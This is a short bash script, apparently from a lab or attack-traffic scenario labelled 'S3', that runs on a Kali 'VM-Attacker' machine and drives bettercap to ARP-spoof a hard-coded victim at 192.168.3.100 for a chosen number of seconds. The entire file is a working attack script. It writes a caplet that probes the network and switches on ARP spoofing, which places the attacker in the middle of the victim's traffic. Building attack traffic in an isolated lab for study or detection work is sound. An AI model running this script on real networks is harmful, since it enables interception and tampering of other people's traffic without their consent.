#!/bin/bash
# S3 — bettercap ARP spoofing
# Run on VM-Attacker (Kali Linux)
# Install: sudo apt install bettercap  OR  sudo snap install bettercap
# Usage: bash vm_attacker_s3_bettercap.sh [duration_seconds]

IFACE="eth0"
VICTIM="192.168.3.100"
DURATION="${1:-600}"

# Check bettercap is installed
if ! command -v bettercap &>/dev/null; then
    echo "bettercap not found. Install with:"
    echo "  sudo apt update && sudo apt install -y bettercap"
    exit 1
fi

echo "S3 — bettercap ARP spoofing"
echo "  Target  : $VICTIM"
echo "  Duration: ${DURATION}s"
echo ""

# Write bettercap caplet
CAPLET_FILE="/tmp/s3_arp.cap"
cat > "$CAPLET_FILE" <<EOF
net.probe on
sleep 5
set arp.spoof.targets $VICTIM
set arp.spoof.internal true
arp.spoof on
sleep $DURATION
arp.spoof off
net.probe off
exit
EOF

sudo bettercap -iface "$IFACE" -caplet "$CAPLET_FILE"

echo "S3 done."
